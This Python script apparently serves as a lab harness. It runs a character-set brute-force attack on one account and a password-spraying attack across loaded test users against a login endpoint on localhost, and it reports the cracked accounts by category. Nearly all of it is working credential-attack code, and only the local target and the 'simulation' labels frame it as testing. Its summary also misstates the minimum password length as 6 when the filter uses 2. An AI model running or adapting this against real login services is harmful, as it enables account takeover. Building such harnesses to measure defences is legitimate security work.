import requests
import json
import itertools
from collections import defaultdict
import os

# =======================================================================
# --- 1. CONFIGURATION (Global Parameters used by multiple functions) ---
# =======================================================================

SERVER_URL = "http://127.0.0.1:5000"
LOGIN_ENDPOINT = f"{SERVER_URL}/login"
DATASET_FILE = "users_dataset.json"
PASSWORD_SPRAY_FILE = "top_1000_password"

# Spraying constraints
MIN_PASSWORD_LENGTH = 2
MAX_TOTAL_ATTEMPTS = 50000

# Brute Force constraints
BRUTE_FORCE_CHARSET = "abcdefghijklmnopqrstuvwxyz0123456789"
BRUTE_FORCE_MIN_LENGTH = 6
BRUTE_FORCE_MAX_LENGTH = 8

# --- Global State ---
TEST_USERS = {}  # MUST be global/defined outside for all functions to access


# --- 2. UTILITY FUNCTIONS ---

def load_users():
    """Loads the registered users from the dataset file."""
    global TEST_USERS
    try:
        if not os.path.exists(DATASET_FILE):
            raise FileNotFoundError(f"Dataset file '{DATASET_FILE}' not found. Run 'test_users.py' first.")

        with open(DATASET_FILE, 'r') as f:
            user_list = json.load(f)
            TEST_USERS = {user['username']: user for user in user_list}
            print(f"Loaded {len(TEST_USERS)} users from {DATASET_FILE}.")
    except Exception as e:
        print(f"FATAL: Error loading user data: {e}")
        exit(1)


def attempt_login(username, password):
    """Sends a login request and returns success status, code, and latency."""

    payload = {"username": username, "password": password}

    try:
        response = requests.post(LOGIN_ENDPOINT, json=payload, timeout=10)

        # Returns success (bool), status_code (int), latency (dummy 0)
        return response.status_code == 200, response.status_code, 0

    except requests.exceptions.ConnectionError:
        print("\nCONNECTION ERROR: Server is not running or unreachable. Exiting.")
        exit(1)
    except requests.exceptions.RequestException as e:
        return False, str(e), 0


# --- 3. ATTACK MODES ---

def run_targeted_brute_force():

    print("\n" + "=" * 50)
    print(f"--- Running TARGETED BRUTE-FORCE Attack (Length {BRUTE_FORCE_MIN_LENGTH} to {BRUTE_FORCE_MAX_LENGTH}) ---")

    if not TEST_USERS:
        print("No users loaded, skipping Brute-Force.")
        return False, 0

    # Local variables
    target_username = list(TEST_USERS.keys())[0]
    bf_attempts_count = 0

    # Loop starts directly at the minimum required length
    for length in range(BRUTE_FORCE_MIN_LENGTH, BRUTE_FORCE_MAX_LENGTH + 1):
        for candidate_tuple in itertools.product(BRUTE_FORCE_CHARSET, repeat=length):
            candidate_password = "".join(candidate_tuple)

            bf_attempts_count += 1

            # Attempt login (Sequential call)
            success, status_code, latency = attempt_login(target_username, candidate_password)

            # Print the current attempt for visibility
            if bf_attempts_count % 100 == 0 or bf_attempts_count <= 10:
                print(f"BF: Attempt #{bf_attempts_count}. User: {target_username}, Pass: '{candidate_password}'...")

            if success:
                print("\n" + "=" * 50)
                print("!!! BRUTE-FORCE SUCCESS !!! (Test Run)")
                print(f"Cracked Password: {candidate_password}")
                print(f"Attempts: {bf_attempts_count}")
                print("=" * 50)
                return True, bf_attempts_count

    print(f"\nBrute-Force completed. Total attempts: {bf_attempts_count}.")
    return False, bf_attempts_count


def run_password_spraying():
    """
    Simulates a SEQUENTIAL Password-Spraying attack, applying filtering and capping.
    """
    print("\n" + "=" * 50)
    print(f"--- Running SEQUENTIAL PASSWORD SPRAYING Attack (Max attempts: {MAX_TOTAL_ATTEMPTS}) ---")
    print(f"Filtering passwords for length >= {MIN_PASSWORD_LENGTH}...")

    # Local variables for tracking state
    cracked_users = {}
    attempts_count = 0
    passwords_processed = 0

    try:
        # Simple file reading (relying on user assertion that file is correct)
        with open(PASSWORD_SPRAY_FILE, 'r') as f:
            lines = f.readlines()

        for line in lines:
            # STOP condition check
            if attempts_count >= MAX_TOTAL_ATTEMPTS:
                print(f"\nSTOPPING: Reached maximum limit of {MAX_TOTAL_ATTEMPTS} total attempts.")
                break

            # String cleaning (only basic strip to remove newlines)
            common_pass = line.strip()

            if not common_pass:
                continue

            # --- CRITICAL FILTER STEP: Length Check ---
            if len(common_pass) < MIN_PASSWORD_LENGTH:
                continue
            # ---------------------------

            # If the password passes the filter, count it as one of the passwords used in the attack
            passwords_processed += 1

            # Print the new password being sprayed
            print(f"\nSPRAYING PASS: '{common_pass}' (Total unique passes filtered: {passwords_processed})")

            # Spray this password across ALL users SEQUENTIALLY
            for username, user_data in TEST_USERS.items():
                if attempts_count >= MAX_TOTAL_ATTEMPTS:  # Secondary stop check
                    break

                if username in cracked_users:
                    continue  # Skip already cracked accounts

                attempts_count += 1

                # Attempt login (Sequential call)
                success, status_code, latency = attempt_login(username, common_pass)

                # Detailed attempt log (print every N attempts for visibility)
                if attempts_count % 500 == 0:
                    print(
                        f"   Checkpoint: Attempt #{attempts_count}. User: {username}...")

                if success:
                    cracked_users[username] = {
                        "password": common_pass,
                        "category": user_data['category'],
                        "attempt_num": attempts_count
                    }
                    print(
                        f"   !!! CRACKED !!! User: {username} ({user_data['category']}) with password: {common_pass}")

            if attempts_count >= MAX_TOTAL_ATTEMPTS:
                break  # Exit the outer loop if limit reached

    except FileNotFoundError:
        print(f"FATAL: Password list file '{PASSWORD_SPRAY_FILE}' not found. Please ensure it's in the directory.")
        return cracked_users, attempts_count
    except Exception as e:
        print(f"FATAL ERROR during Password Spraying: {e}")
        return cracked_users, attempts_count

    # Final Summary
    total_attempts = attempts_count

    print("\n" + "=" * 50)
    print("!!! PASSWORD SPRAYING SUMMARY !!!")
    print(f"Passwords Tested (Min Length 6): {passwords_processed}")
    print(f"Total attempts: {total_attempts}")

    print(f"Cracked Accounts: {len(cracked_users)} out of {len(TEST_USERS)}")

    # Summary by category
    category_cracks = defaultdict(int)
    for user_info in cracked_users.values():
        category_cracks[user_info['category']] += 1

    print("Cracked Users by Category:")
    for category, count in category_cracks.items():
        print(f"  - {category.capitalize()} Users: {count}")

    print("=" * 50)

    return cracked_users, total_attempts


# --- 4. MAIN EXECUTION ---

if __name__ == "__main__":
    load_users()

    print("\n[--- Starting Baseline Attack Against Zero-Security Server ---]")

    # Run Brute-Force (measures cracking time against one target)
    brute_force_success, bf_attempts = run_targeted_brute_force()

    # Run Password Spraying (measures accounts cracked across all targets)
    spray_cracks, spray_attempts = run_password_spraying()

    print("\n--- BASELINE ATTACK SIMULATION COMPLETE ---")
